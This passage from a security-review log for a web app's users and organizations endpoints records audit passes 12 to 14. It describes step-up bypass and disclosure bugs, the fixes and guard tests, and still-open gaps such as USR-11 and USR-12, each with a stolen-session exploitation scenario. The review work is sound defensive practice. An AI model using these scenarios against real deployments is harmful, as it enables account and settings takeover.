**Why MED, not LOW:** the disclosed data (custom tier names) is not PII, a secret, or a credential, which bounds the severity — but the bug is a complete, directly-reachable bypass of an access restriction the codebase treats deliberately (a dedicated backend permission gate _and_ a frontend workaround written specifically to avoid exposing even an error response to an unprivileged caller), reachable by any authenticated org member with a single crafted request and no precondition beyond having an account.

**Fix:** hoisted the `members.manage` permission check in front of the `_accepted_member_status_or_400` call, for the self-edit case only (a non-self edit already proved `members.manage` via the earlier `is_self` block, so no duplicate check is added there). An unauthorized self-editor now gets the same 403 the `restricted_fields` check would eventually have given, before any Organization/tier lookup runs — so the validator's 400 (and the tier-id list inside it) is reached only by a caller already known to hold `members.manage`. Verified the fix does not block a legitimate `members.manage` holder: a caller who holds the grant still reaches `_accepted_member_status_or_400` exactly as before (confirmed by test).

**Guard tests:** `backend/tests/test_user_profile_permissions.py::test_a_member_cannot_probe_the_tier_ladder_through_member_status` (asserts 403, and that `db.execute` is awaited exactly once — proving the Organization/tier lookup never ran) and `::test_members_manage_still_reaches_the_tier_validator` (asserts a `members.manage` holder still reaches the validator and gets its 400, proving the guard does not regress the legitimate path). Both confirmed red against the unfixed code before this fix was applied (Pitfall #37): with the permission guard removed, the lone mocked `db.execute` result (the unprivileged caller's own permission row) is consumed directly by the validator's Organization lookup instead, and the test fails with `AttributeError: 'types.SimpleNamespace' object has no attribute 'settings'` rather than the expected 403 — a different failure shape than the assertion itself, but conclusive proof the unfixed code does not stop at the permission check. Both pass cleanly once the fix is restored.

**Severity reasoning:** MED — a real, unauthenticated-by-permission (though authenticated-by-session) disclosure of organization configuration data across an intentional access boundary, bounded by the data's low sensitivity and by the bug not extending to the write itself.

**1 fix applied this pass** (USR-14). 0 new flagged findings — the four standing findings (USR-5, USR-8, USR-11, USR-12) are unchanged and already recorded as open owner decisions.

### Guard tests added (pass 14)

`backend/tests/test_user_profile_permissions.py::test_a_member_cannot_probe_the_tier_ladder_through_member_status` and `::test_members_manage_still_reaches_the_tier_validator` (USR-14, both detailed above).

### Completion gate (pass 14)

| Check                                                                         | Result                                                                       |
| ----------------------------------------------------------------------------- | ---------------------------------------------------------------------------- |
| `flake8 app/ tests/ alembic/` (installed 7.4.1)                               | ✅ 0 violations                                                              |
| `black --check app/ tests/ alembic/` (installed 26.10.1)                      | ✅ 2776 files unchanged                                                      |
| `isort --check-only app/ tests/ alembic/` (installed 9.0.2)                   | ✅ clean                                                                     |
| `python3 scripts/validate_migrations.py --strict`                             | ✅ 684 revisions, single head `5781476f2012`                                 |
| `python3 scripts/check_route_permissions.py --strict` (repo root)             | ✅ 283 routes, 0 errors, 0 warnings                                          |
| `pytest tests/ -q -k "user or organization or member_status or member_leave"` | ✅ 1,431 passed, 1 pre-existing environment-only skip (`py_vapid`), 0 failed |
| `cd frontend && npm run typecheck`                                            | ✅ 0 errors                                                                  |
| `cd frontend && npm run lint`                                                 | ✅ 0 errors, 0 warnings                                                      |

All three backend linters (flake8, black, isort) were already installed at CI's pinned versions in this sandbox — checked (`flake8 --version`, `black --version`, `isort --version`) before running rather than assumed. One source file (`backend/app/api/v1/endpoints/users.py`) and one test file (`backend/tests/test_user_profile_permissions.py`) were changed this pass; no other file needed a fix.

---

## Pass 13 (2026-10-28, watchdog pickup) — real delta (phone/address/email/leave-reason encryption at rest, passkey admin routes, numeric bounds, null-refusal fix, forms-embed origin settings, Gmail delegated service account), 1 fixed (USR-13, HIGH), 2 new findings (USR-12 MED flagged; USR-13 HIGH fixed)

**Update (third commit) — USR-13 found and fixed.** A GitHub Copilot review comment on this PR, made while correcting USR-12's write-up (see the second-commit update below), pointed out that the generic `PATCH /organizations/settings` "also accepts `auth` and `file_storage`" — read literally rather than dismissed as a wording nit, this is a complete, unconditional bypass of the `require_stepup` gate pass 12's `8b0ba129` added to the dedicated `/settings/auth` and `/settings/file-storage` routes: the generic route's schema (`OrganizationSettingsUpdate.auth`/`.file_storage`) reaches the identical `OrganizationService.update_organization_settings` write with no step-up dependency of its own. Confirmed exploitable (not merely theoretical): the frontend never submits `auth`/`file_storage` through the generic endpoint (`userServices.ts` calls only the dedicated routes), so nothing legitimate relies on the gap, and `ensure_stepup` — a conditional-step-up helper already used four times in `auth.py` for exactly this "some calls need it, most don't" shape — was sitting unused for settings routes. Fixed by calling `ensure_stepup` in the generic handler whenever the submitted body contains `auth` or `file_storage`. See **USR-13** below.

**Step 0.** `search_pull_requests` for `is:pr is:open head:claude/security-review-` returned 0 matches — no security-review PR open. PR #3809 (Feature 06, Elections & ballots, pass 13) had already merged (`3f1d5b94`) with no open rotation PR behind it. `PROGRESS.md`'s rotation table had row 06 at `✅` and row 07 (Users & organizations) as the first `⬜` on a freshly fast-forwarded `main`, matching the task's own instruction.

Separately: a duplicate-rotation artifact from pass 12 was found and is noted here rather than re-litigated — PR #3696 (also Feature 07, pass 12, opened 7 minutes after the kept PR #3695 by a second concurrent watchdog session) was closed as a duplicate by the repo owner before this pass started; #3695 is the one that merged (`223b4ae7`) and is this pass's baseline. No action needed.

**Scope:** the same twelve files prior passes declared: `endpoints/users.py`, `endpoints/organizations.py`, `endpoints/member_status.py`, `endpoints/member_leaves.py`, `services/user_service.py`, `services/organization_service.py`, `services/member_leave_service.py`, `models/user.py`, `schemas/user.py`, `schemas/organization.py`, `app/mcp/tools/members.py`, `app/mcp/tools/organization.py`. **Baseline:** `223b4ae7` (PR #3695's merge, pass 12). **Head:** `origin/main` at review time. `git diff --stat 223b4ae7..origin/main` across the twelve: 456 insertions / 54 deletions across 7 files (`member_status.py`, `organizations.py`, `users.py`, `models/user.py`, `schemas/organization.py`, `schemas/user.py`, `organization_service.py`) — `member_leaves.py`, `user_service.py`, `member_leave_service.py`, and both MCP files are byte-identical to pass 12. `git log --no-merges 223b4ae7..origin/main -- <declared files>` narrows this to **11 commits touching a declared file directly**; every one read in full via `git show`, not sampled.

**Not a zero-delta pass — eleven real commits, each reviewed end to end against this feature's files:**

- **`fde3d647` + `b48d63f2` + `4dde59aa` (encrypt phone/address, email, and leave/waiver-reason columns at rest) reviewed in `models/user.py`; all three sound.** `User.phone`, `.mobile`, `.address_street/_city/_state/_zip`, `.email`, `.personal_email` and `MemberLeaveOfAbsence.reason` move to `EncryptedText` (AES-256-GCM); `User.email` gains a companion `email_hash` (keyed HMAC, recomputed on every ORM write via `keep_email_fingerprint`) and the old `idx_user_org_email` unique index is replaced by `idx_user_org_email_hash`. Confirmed no remaining `User.email ==` (or `Prospect.email ==`/`personal_email ==`) equality comparison anywhere in `app/` that would now silently compare ciphertext (`grep -rn "User\.email =="` etc., 0 hits repo-wide) — every comparison site, including the two in this feature's own `users.py` (`create_member`'s duplicate-email check, `update_contact_info`'s email-in-use check), was migrated to `User.email_hash.in_(email_fingerprints(...))` in the same window (`43c11090`), still org-scoped. The three migrations (`5510d5ff49eb`, `b8236e29ec44`, `b74bcce55c11`) are each idempotent (re-running skips ciphertext), refuse to run without `ENCRYPTION_KEY` only when rows exist, handle `create_all`-only tables (Pitfall #26), and `b8236e29ec44` additionally pre-checks for any two members/active-applications that would collide once trimmed/lower-cased before touching any DDL — read in full, not taken on the commit message's word.
- **`9773454e` (`RefusesNull` on `UserUpdate`/`ContactInfoUpdate`) reviewed in `schemas/user.py`; sound, closes a real gap.** Seven fields (role name/description/permissions/priority, contact-info email/notification_preferences, profile `emergency_contacts`) previously accepted an explicit `null` with a 200 and silently left the field unchanged; they now answer 422. No permission behavior changed.
- **`907436a0` (passkeys as a second MFA factor) reviewed in `organizations.py`/`users.py`/`schemas/user.py`; sound — two new routes added to `users.py`, both correctly gated.** `GET /{user_id}/passkeys` (`admin_list_passkeys`) and `DELETE /{user_id}/passkeys/{passkey_id}` (`admin_remove_passkey`) both resolve the target through `_resolve_passkey_admin_target`, which filters on `User.id` **and** `User.organization_id` (XC-3 compliant) before touching anything. `admin_remove_passkey` additionally calls `_enforce_account_reset_ceiling` (the same privilege-ceiling check `delete_user` uses) and carries `_stepup: User = Depends(require_stepup)`, ordered after its `require_permission` dependency — confirmed present in `STEPUP_HANDLERS` (`backend/tests/test_mfa_policy.py:396`) and in the AST-derived `_handlers_with_stepup()` set, so the wiring test's exact-match assertion already covers it. Neither route appears in `tests/permissionless_route_baseline.txt` (correctly — both require `members.manage`/`users.create`). `get_setup_checklist`'s MFA-adoption count (`organizations.py`) now counts a passkey as a second factor alongside `mfa_enabled`, via a correctly-shaped `EXISTS` subquery scoped by `User.id` (no new by-id query).
- **`dd4ba98a` (numeric field bounds) reviewed in `schemas/organization.py`; sound** — `smtp_port` gets `ge=1, le=65535`, `MembershipTier.years_required` gets `le=INT32_MAX`. Narrows acceptable input, does not change any permission or org-scoping logic.
- **`90618aaa` (public-form embedding) reviewed in `organizations.py`/`schemas/organization.py`; sound, and the new route is a genuine header-injection defense.** The one new route in `organizations.py`'s route count, `PATCH /settings/forms` (`update_forms_settings`), is gated on `settings.manage`/`organization.update_settings`, audited (records the origin list, not just "changed"), and writes through the existing deep-copy-based `update_organization_settings` (Pitfall #12 compliant, pre-existing). `FormsSettings.embed_allowed_origins` is bounded (`max_length=MAX_EMBED_ORIGINS` = 10) and validated by `normalize_embed_origin` (`app/utils/embed_origins.py`), which requires an exact `https://host[:port]` origin via a regex that rejects a path, wildcard, or any character (space, semicolon, quote) that could break out of the `Content-Security-Policy: frame-ancestors` header it is written into — read in full, not inferred from the docstring.
- **`097883d8` (Gmail delegated service account) reviewed in `organizations.py`/`schemas/organization.py`/`organization_service.py`; the gating logic itself is sound, but it surfaces a new instance of this same pass's step-up gap — see USR-12 below.** `google_service_account_key` is in `_EMAIL_SECRET_FIELDS`/redacted by `.redacted()` (confirmed, not inferred); `OrganizationService.update_organization_settings`'s new `may_configure_delegated_email` parameter (server-derived from `user_has_permission(current_user, "admin.access")`, never client-supplied) is checked before DDL/writes and raises `PermissionError` (→ 403 via `handle_service_errors`, confirmed in `app/core/utils.py`) whenever the stored section would switch to or keep a service account under a changed identity, or a fresh (non-redacted) key is submitted, and the caller lacks `admin.access`. `check_email_settings` (`POST /settings/email/test`) resolves the real decrypted secret server-side to test it but never echoes it back to the client — only a pass/fail test result.
- **`0a7e2a9e` + `5ff7fbb9` (template-off check, then attachments, for the Member Dropped email) reviewed in `member_status.py`; both sound, notification-correctness fixes rather than security defects.** `5ff7fbb9` additionally fixes a Pitfall #33 violation in the same function (an f-string log message naming the member's email address is replaced with an id-only, argument-formatted one) and resolves template attachments through `confined_template_attachments`, confined to the organization — confirmed, not assumed.

**USR-12 (new) — the Gmail delegated-service-account gate added this window raises the stakes of an existing step-up gap on the route that configures it.** `097883d8` makes `PATCH /organizations/settings/email` able to configure a domain-wide-delegated service account that can send as **any address in the department's Google Workspace domain** — strictly more capability than the SMTP/App-Password/OAuth options the route already held. The route's own permission gate (`settings.manage`/`organization.update_settings`) is unchanged, and the service-layer `admin.access` check for this specific capability is sound (see above) — but `update_email_settings` is not in `STEPUP_HANDLERS`, unlike its two siblings in the identical "Security and policy changes" category, `update_auth_settings` and `update_file_storage_settings`, both of which gained `require_stepup` in pass 12's own `8b0ba129`. A stolen **live session** belonging to an `admin.access` holder (the same precondition `AUTH-23`/`PERM-10`/`PERM-11`/`USR-11` all name) can set up or change this capability with no re-verification — unlike the two sibling settings routes, which would ask for one. Confirmed by reading `update_email_settings` (`organizations.py:269-276`) directly: its `Depends` list carries only `require_permission(...)`, no `require_stepup`.

**Why flagged, not fixed:** same reasoning as `USR-11`/`PERM-10`/`PERM-11`/`AUTH-23` — `STEPUP_HANDLERS` is Feature 01's own pinned, exact-set-equality-checked list (`test_step_up_is_on_exactly_the_documented_handlers`), so adding a handler to it is a deliberate behavior change (every `settings.manage` holder saving _any_ email setting, not just the service-account one, would face a re-verification prompt, since the route has no narrower hook to gate only the dangerous branch without restructuring it) that belongs to the step-up mechanism's owner, not a mechanical fix inside this review. **Severity: MED** — same bound as the sibling findings: a stolen-session attacker gets one additional "security and policy change" outcome without the friction its siblings already impose. Mirrored into `docs/KNOWN_LIMITATIONS.md`.

**All 87 routes across the four principal files re-enumerated by AST, not sampled** (**34** `users.py`, up from 32 for the two new passkey admin routes / **30** `organizations.py`, up from 29 for the new `update_forms_settings` route / 16 `member_status.py`, unchanged / 7 `member_leaves.py`, unchanged). Every route carries an auth-looking dependency (`get_current_user`, `require_permission`, `PermissionChecker`/`AllPermissionChecker`, or `require_stepup` layered on one of those); `member_leaves.py`'s `create_leave_of_absence` (`require_all_permissions`) re-confirmed manually as in pass 12. No new by-id route appeared without an org-scoped fetch. No new `.ilike()`/`.like()` without `escape=`, raw `csv.writer`, or `window.confirm`/`alert`/`prompt` in the diff against any of the twelve backend files (grepped the full `223b4ae7..origin/main` diff for these files, 0 hits). No frontend file under this feature's module paths changed this window (the Gmail service-account frontend "follows separately" per `097883d8`'s own commit message; the passkey frontend and the forms-embed frontend both landed in commits outside `users`/`organizations` module paths and are other features' territory — spot-checked, not reviewed in depth here).

**Re-verified against live source, not re-derived — all three standing findings unchanged, confirmed by reading the current files directly:**

- **USR-5** (LOW/MED, unbounded lists; narrowed by the owner, partially fixed, remainder accepted) — `get_archived_members` (`member_status.py:1113-1152`) read directly: still a bare `.all()` with no pagination, `order_by(User.archived_at.desc())` only. `user_service.py`/`member_leaves.py`/`member_leave_service.py` are byte-identical to pass 12. Unchanged; still accepted per the owner's recorded decision.
- **USR-8** (MED, `GET /users` sends the full roster record to every `members.view`/`users.view` holder; narrowed by the owner via `GET /users/directory`, remainder accepted) — `list_users` (`users.py:144-189`) read directly: still gated on `require_permission("users.view", "members.view", "members.manage")` with contact-field redaction as the only limiter, no row cap. `user_service.py` untouched this window. Still open per the owner's decision, unchanged.
- **USR-11** (MED, step-up gap on `change_member_status`/`archive_member`; flagged pass 12) — both handlers read directly this pass (`member_status.py:332-338`, `:968-973`): neither carries `require_stepup`, and neither is in `STEPUP_HANDLERS` (confirmed at `tests/test_mfa_policy.py:370-397`). Unchanged since pass 12; still an open owner decision.

## Findings

### USR-12 — MED — The Gmail domain-wide-delegated-service-account capability added this pass is reachable through `update_email_settings`, which — unlike its two step-up-gated siblings in the same policy category — requires no re-verification — FLAGGED (not fixed)

**What:** `097883d8` added a Gmail "service account" authentication method to `EmailServiceSettings` that sends through a domain-wide delegated service account, capable of sending as any address in the department's Google Workspace domain. Configuring or changing it requires `admin.access` (checked server-side in `OrganizationService.update_organization_settings`, fails closed) — but the route that reaches it, `PATCH /organizations/settings/email` (`update_email_settings`), carries no `require_stepup`, unlike `update_auth_settings` and `update_file_storage_settings`, both gated in the identical "Security and policy changes" category of `STEPUP_HANDLERS` since pass 12's `8b0ba129`.

**Where:** `backend/app/api/v1/endpoints/organizations.py:269-276` (`update_email_settings`, no `require_stepup`); compare `:` the `update_auth_settings`/`update_file_storage_settings` entries in `backend/tests/test_mfa_policy.py:376-377` (both gated). The `admin.access` gate itself: `backend/app/services/organization_service.py:547-561` (`may_configure_delegated_email` check, sound). **A second, unguarded write path reaches the identical check:** the generic `PATCH /settings` (`update_organization_settings`, `organizations.py:151-194`) accepts a full settings body including `email_service` and calls the same `OrganizationService.update_organization_settings(..., may_configure_delegated_email=...)`, also with no `require_stepup`. A fix confined to `update_email_settings` would leave this route open to the identical attack.

**Google-side prerequisite the scenario above omitted:** this is not "supply any attacker-owned key." `_refresh_error_message` (`backend/app/utils/google_oauth.py:175-196`) shows Google itself refuses to issue a token (`unauthorized_client`) unless the service account's client ID has already been explicitly authorized for the `gmail.send` scope under Domain-wide Delegation in the organization's own Google Admin console — a step only the organization's Google Workspace admin can take, independently of anything the Logbook stores. The attacker therefore needs either a key the organization itself already delegated (most plausibly by stealing that key, not inventing one) or control of the Workspace Admin console — not merely a stolen Logbook session. **Also:** `organization_service.py:562-566` clears the stored key fields whenever the sending identity changes and no fresh key is supplied, so swapping the From address alone, without also supplying an already-authorized key, does not establish the impersonation.

**Failure scenario (revised):** an attacker who has obtained both the **live session** of an organization administrator (the same stolen-cookie/unattended-device precondition `AUTH-23`, `PERM-10`, `PERM-11` and `USR-11` all name) **and** a Gmail service-account key the organization's Google Admin console has already authorized for domain-wide delegation (e.g. by also exfiltrating that key, or by holding Workspace-admin access) can call either `PATCH /organizations/settings/email` or the generic `PATCH /organizations/settings` to set `google_auth_method=service_account` and supply that key, with no second-factor re-verification on the Logbook side — then send email as any address in the department's Workspace domain. The missing re-verification is real, but the blast radius is bounded by that Google-side prerequisite, not by the Logbook session alone — narrower than the sibling findings, which need nothing beyond the stolen session itself.

**Impact:** MED, narrower than first stated — revised after a Copilot review comment on this PR caught both omissions above. A stolen-session attacker reaches one more "security and policy change" outcome without the friction its siblings already impose, but only once they also hold a Gmail service-account key the organization's own Google Admin console has already authorized for domain-wide delegation — the Logbook session alone is not sufficient, unlike the sibling findings. Not a new escalation path (the attacker already holds `admin.access` via the stolen session) and not a secret-disclosure bug (the key is never echoed back); it is a missing re-verification step, gated behind a Google-side prerequisite the Logbook does not control.

**Why flagged, not fixed:** `STEPUP_HANDLERS` is Feature 01's own pinned, exact-set-equality-checked list (`test_step_up_is_on_exactly_the_documented_handlers`), so adding `update_email_settings` to it is a deliberate behavior change — the route also saves ordinary, low-stakes settings (SMTP host, From name, toggling email off), so gating the _whole_ route would ask for re-verification on every save, not just the dangerous branch. A correct fix needs to cover **both** write paths (`update_email_settings` and the generic `update_organization_settings`), likely via either a narrower endpoint for the service-account fields (as `update_file_storage_settings`/`update_auth_settings` already are, narrow routes with a single concern) or a conditional step-up inside the handler shared by both — all are product/architecture decisions for the step-up mechanism's owner, not a mechanical fix inside this review.

**Fix:** not applied. Mirrored into `docs/KNOWN_LIMITATIONS.md`.

**Severity reasoning:** MED — same control gap as `AUTH-23`/`PERM-10`/`PERM-11`/`USR-11`, applied to a fourth instance introduced by this pass's own feature work, not a distinct vulnerability class — but bounded by the Google-side authorization prerequisite, which the sibling findings don't need.

**0 application-code defects fixed this pass** — the one new finding is flagged for an owner decision, consistent with the disposition this rotation already gives the identical mechanism's other gaps.

### USR-13 — HIGH — The generic `PATCH /organizations/settings` bypasses the `require_stepup` gate on `auth`/`file_storage` entirely — FIXED

**What:** `OrganizationSettingsUpdate` (the generic settings-PATCH schema) declares `auth: Optional[AuthSettings]` and `file_storage: Optional[FileStorageSettings]` — the exact same shapes the dedicated `update_auth_settings`/`update_file_storage_settings` routes accept — and the generic handler passes `settings_update.model_dump(exclude_unset=True)` straight through to `OrganizationService.update_organization_settings`, the same service method those two dedicated routes call. The dedicated routes both carry `_stepup: User = Depends(require_stepup)` (added in pass 12's `8b0ba129` specifically to close this class of gap); the generic route carries no step-up dependency at all. Nothing in the service layer or the generic route rejects, ignores, or otherwise special-cases an `auth`/`file_storage` key arriving through it — unlike `email_link_domain` and the S3-activation key, which the same service method already strips from an incoming `settings_update` dict for precisely this reason (`organization_service.py:468-476`, pre-existing).

**Where:** `backend/app/api/v1/endpoints/organizations.py` — generic handler `update_organization_settings` (was `:151-194`, no step-up check); dedicated, correctly-gated siblings `update_auth_settings`/`update_file_storage_settings` (`:831-843`/`:605-613` before this fix). Schema: `backend/app/schemas/organization.py:1634-1659` (`OrganizationSettingsUpdate`, declares both fields with no narrower sub-schema). The pre-existing analogous fix this one mirrors: `backend/app/services/organization_service.py:468-476`.

**Failure scenario:** an attacker who has obtained a `settings.manage` holder's **live session** (no `admin.access` needed — this permission is the same one both dedicated routes already require) calls `PATCH /organizations/settings` with `{"auth": {"provider": "google", "google_client_id": "...", "google_client_secret": "..."}}` or `{"file_storage": {"platform": "s3", ...}}`. Unlike calling the dedicated `/settings/auth` or `/settings/file-storage` routes directly, this is accepted immediately with no re-verification prompt — completely routing around the control pass 12 shipped. Changing the SSO provider lets the attacker redirect future logins through an identity provider they control; changing the file-storage platform redirects where newly uploaded files are read from and written to.

**Why this is HIGH, not MED like its siblings:** `AUTH-23`/`PERM-10`/`PERM-11`/`USR-11`/`USR-12` are all "a capability lacks the re-verification its siblings have." This is different in kind: the re-verification pass 12 already shipped for `auth`/`file_storage` _specifically_ is rendered moot by an alternate route that reaches the identical write. It is a complete bypass of an existing, believed-deployed control, not merely a missing one — and unlike USR-12's Gmail scenario, there is no Google-side (or any other external) prerequisite narrowing it: a stolen Logbook session is sufficient on its own.

**Fix:** `update_organization_settings` now calls `ensure_stepup(db, token)` — the same conditional-step-up helper already used four times in `auth.py` for passkey/recovery-code routes that need re-verification only on some calls — whenever `settings_dict` contains `auth` or `file_storage`. Ordinary saves through this route (`modules`, `forms`, `membership_id`, `scheduling`, appearance, etc.) are unaffected and still ask for no re-verification, matching the route's own docstring claim that it "accepts the full settings body" — it now also enforces the same control the narrow equivalent of that claim already does. Confirmed no legitimate caller is broken: the frontend (`userServices.ts`) only ever submits `auth`/`file_storage` through the dedicated routes, never through the generic one.

**Guard tests:** `backend/tests/test_mfa_policy.py::TestGenericSettingsStepUp` (4 cases) — submitting `auth` or `file_storage` through the generic endpoint without a fresh step-up is refused with 403; submitting either with a fresh step-up succeeds; submitting neither (e.g. `forms`) never calls `ensure_stepup` at all. Deliberately calls the endpoint function directly (as `TestEndpointsPassTheAdministratorFlag` in `test_gmail_service_account_settings.py` already does for the sibling email-settings route) rather than building a full HTTP app, and relies on the file's own `@pytest.mark.real_stepup` module marker so the autouse "treat every session as fresh" fixture doesn't mask the behavior under test. This handler intentionally does **not** join `STEPUP_HANDLERS`/`_handlers_with_stepup()` in this same file — that AST sweep looks for `require_stepup` as an always-on `Depends` default, and this fix is deliberately conditional (an always-on dependency would ask for re-verification on every low-stakes save through this route).

**Severity reasoning:** HIGH — a complete bypass of an already-shipped security control, reachable with nothing beyond the stolen session the control exists to blunt, on two of the most consequential settings an organization has (identity provider, file storage).

### Guard tests added (pass 13)

`backend/tests/test_mfa_policy.py::TestGenericSettingsStepUp` (USR-13, 4 cases, detailed above). None for USR-12 — it remains flagged, not fixed; a guard test for an unfixed, disclosed gap would freeze the gap rather than catch a regression (same reasoning pass 12's USR-11 and PERM-10/PERM-11 gave).

## Pass 12 (2026-10-25, watchdog pickup) — real delta (step-up MFA requirement, Google Drive remote storage, Member ID Cards auto-suspend wiring, DOB/emergency-contact encryption, 99-column NOT NULL sweep), 0 fixed, 1 new finding (USR-11, MED, flagged)

**Step 0.** `search_pull_requests` for `is:pr is:open head:claude/security-review-` returned 0 matches — no security-review PR open. PR #3691 (Feature 06, Elections & ballots, pass 12) had already merged, docs-only, with no open rotation PR behind it; the dedicated review session (`session_011T1ZyyLrD5HagusgK9uDw2`) was unreachable, so this is a watchdog pickup. `PROGRESS.md`'s rotation table had row 06 at `✅` and row 07 (Users & organizations) as the first `⬜`, confirmed against the task's own instruction before branching.

**Scope:** the same twelve files prior passes declared: `endpoints/users.py`, `endpoints/organizations.py`, `endpoints/member_status.py`, `endpoints/member_leaves.py`, `services/user_service.py`, `services/organization_service.py`, `services/member_leave_service.py`, `models/user.py`, `schemas/user.py`, `schemas/organization.py`, `app/mcp/tools/members.py`, `app/mcp/tools/organization.py`. **Baseline:** `60ac18fd` (PR #3569's merge, pass 11). **Head:** `origin/main` at review time (`9f02e420`). `git diff --stat 60ac18fd..origin/main` across the twelve: `member_status.py` +25, `organizations.py` +164/-?, `users.py` +8, `models/user.py` +22, `schemas/organization.py` +77, `organization_service.py` +2/-1 — 235 insertions / 63 deletions across six files (`member_leaves.py`, `user_service.py`, `member_leave_service.py`, `schemas/user.py`, the two MCP files are byte-identical to pass 11). `git log --no-merges 60ac18fd..origin/main -- <declared files>` narrows this to **6 commits touching a declared file directly**; every one read in full via `git show`, not sampled.

**Not a zero-delta pass — real feature work, including one security-hardening commit that lands a real gap in this feature's own file:**

- **`8b0ba129` (require MFA/step-up re-verification of privileged members before sensitive actions) reviewed end to end against this feature's files; closes a real gap on `delete_user` and `admin_reset_password`/`admin_reset_mfa`, but leaves two structurally identical sibling mutations in the same file set uncovered (USR-11, below).** `assign_user_roles`/`add_role_to_user`/`remove_role_from_user`, `delete_user`, `admin_reset_password`, `admin_reset_mfa` and `anonymize_member` (`users.py`) and `update_file_storage_settings`/`update_auth_settings` (`organizations.py`) all gained `_stepup: User = Depends(require_stepup)`, verified present at each call site and ordered after the route's own permission dependency (`require_stepup`'s own docstring: "Add it as a parameter AFTER the route's permission dependency, so a caller who lacks the permission is told that rather than asked to re-verify" — confirmed true for all nine). `require_stepup` (`dependencies.py:463-487`) reads a per-**session** `stepup_verified_at` stamp written only by `POST /auth/step-up`, checked against `STEPUP_WINDOW_MINUTES` (10) — server-side, so a step-up on one device never unlocks another. The frontend's retry is fully generic (`isStepUpRequired`/`requestStepUp` in `utils/stepUp.ts`, wired into both axios instances' response interceptors): any 403 carrying `AUTH_STEPUP_REQUIRED` opens the re-verification modal and retries the original request, so gating a new handler needs no frontend change. `STEPUP_HANDLERS` in `backend/tests/test_mfa_policy.py` is an AST-checked, exact-set-equality-pinned list (`test_step_up_is_on_exactly_the_documented_handlers`) — confirmed it lists precisely the nine call sites above for this feature's files, no more, no fewer. **But `member_status.py`'s `change_member_status` (`:313`) and `archive_member` (`:950`) — both bound by the identical `_enforce_account_reset_ceiling` call `delete_user` uses, added together with it in pass 11's own `5fc2c5f9`/`f2732e7b` as three equally privilege-ceiling-sensitive mutations — did not gain `require_stepup`, and are not in `STEPUP_HANDLERS`.** This is a new finding (USR-11), not a re-derivation of PERM-10/PERM-11 (which this same pass found the identical gap shape in `users.py`'s rank-granting paths and `operational_ranks.py`'s rank CRUD): those reviews ran before Feature 07's own files were in scope for this lap, so neither could have seen this pair.
- **`0cbddbb3` + `fd2c8e03` (remote-storage platform interface, then Google Drive as a second platform) reviewed in `organizations.py`/`schemas/organization.py`; sound.** The two new generic routes (`POST /settings/file-storage/activate`, `POST /settings/file-storage/deactivate`, replacing the S3-only pair which stay as aliases) derive `organization_id` only from `current_user` (unchanged XC-3), and `activate_file_storage` keeps the pre-existing rate limit (`_rate_limit_settings_test_storage`). `FileStorageStatusResponse.location` (new) is documented "never a secret" — traced to `GoogleDriveConfig.describe()` (`google_drive_storage.py:137-146`), which returns only `shared_drive_id`, `folder_id`, and the service account's `client_email` (derived, not the private key); `S3Config.describe()` likewise never includes `s3_secret_access_key`. The activation record's `fingerprint` (an HMAC, not a secret itself, but excluded anyway) is explicitly filtered out of `location` at `organizations.py`'s `_file_storage_status`. The generic settings-injection guard pass 11 praised (`organization_service.py:446-450`, stripping `FILE_STORAGE_ACTIVATION_KEY` from the bare `PATCH /settings` path) is keyed on the platform-neutral `file_storage_activation` settings key — confirmed it was never S3-specific, so it already covers the Google Drive activation record with no change needed. `google_drive_service_account_key` (new secret field) is in `_FILE_STORAGE_SECRET_FIELDS` and redacted by `FileStorageSettings.redacted()` — checked directly, not inferred.
- **`f2f821e3` (Member ID Cards admin page) wires `sync_cards_with_member_status` into `change_member_status`/`undo_member_drop`/`archive_member` (`member_status.py`); reviewed, sound, and outside this feature's declared scope beyond the call sites.** `nfc_card_status_sync.py` (Feature 13's own territory) filters every query on both `organization_id` and `user_id` (`:84-90`), runs in the caller's existing transaction (no separate commit), and only cards it itself auto-suspended (`auto_suspended = True`) are ever auto-restored — an officer's own suspension is untouched. Spot-checked only, per pass 11's precedent for reviewing a call site into another feature's service file.
- **`107b09c2` (encrypt `date_of_birth`/`emergency_contacts` at rest) reviewed in `models/user.py`; sound, closes a real gap.** `User.date_of_birth` moves from plain `Date` to `EncryptedDate`, `User.emergency_contacts` from plain `JSON` to `EncryptedJSON` (AES-256-GCM). Checked that no file in this feature's scope filters or sorts on either column in SQL (`grep -n "date_of_birth" users.py member_status.py user_service.py organization_service.py`: 3 hits, all plain Python field reads/writes, e.g. the anonymize-member PII scrub nulling it — no `.where()`/`.order_by()` use). The migration (`3f2593e8071e`) is idempotent (re-running skips already-ciphertext values), refuses to encrypt without `ENCRYPTION_KEY`, and its downgrade decrypts — read in full, not taken on the commit message's word.
- **`609e04d2` (99 columns NOT NULL, as upgraded databases already are) touches `models/user.py`'s `status` column only (`nullable=True`→`False`, `server_default="active"`); no query or permission logic changed.** The accompanying migration (`6dce1364ff7e`, reviewed in an earlier pass's scope and re-confirmed unconditional here) backfills before tightening and skips a `create_all`-only table — Pitfall #35/#26 compliant, re-verified via `validate_migrations.py --strict` below.

**All 84 routes across the four principal files re-enumerated by AST, not sampled** (32 `users.py` / **29** `organizations.py`, up from 27 for the 2 new generic storage routes / 16 `member_status.py`, unchanged / 7 `member_leaves.py`, unchanged). Every route carries an auth-looking dependency (`get_current_user`, `require_permission`, `PermissionChecker`/`AllPermissionChecker`, or `require_stepup` layered on one of those) — the one apparent miss (`member_leaves.py`'s `create_leave_of_absence`) uses `require_all_permissions(...)`, a factory name outside the AST scan's checked-name list, manually confirmed gated. No new by-id route appeared without an org-scoped fetch; `organizations.py` still carries no by-id path parameter beyond the pre-existing allowlisted `/retention-policy/{record_class}`. No new `.ilike()`/`.like()` without `escape=`, raw `csv.writer`, or `window.confirm`/`alert`/`prompt` in any of the twelve backend files or the one frontend file this delta touched (`StorageLocationPanel.tsx` — grepped fresh, 0 hits on all three classes).

**Re-verified, not re-derived — both standing findings unchanged, neither touched by this window's delta:**

- **USR-5** (LOW/MED, unbounded lists; narrowed by the owner, partially fixed, remainder accepted) — `get_archived_members`, `list_users_with_roles`, `MemberLeaveService.list_leaves` are all in files this window's diff did not touch (`member_leaves.py`, `user_service.py`, `member_leave_service.py` are byte-identical to pass 11). Unchanged in shape; still accepted-as-is per the owner's recorded decision.
- **USR-8** (MED, `GET /users` sends the full roster record to every `members.view` holder; narrowed by the owner via `GET /users/directory`, remainder accepted) — `UserService.get_users_for_organization`, `UserListResponse`, `list_users` are all unchanged this window (`user_service.py` untouched; `users.py` grew only inside the step-up/stepup-dependency lines, not inside this region). Still open per the owner's decision, unchanged.
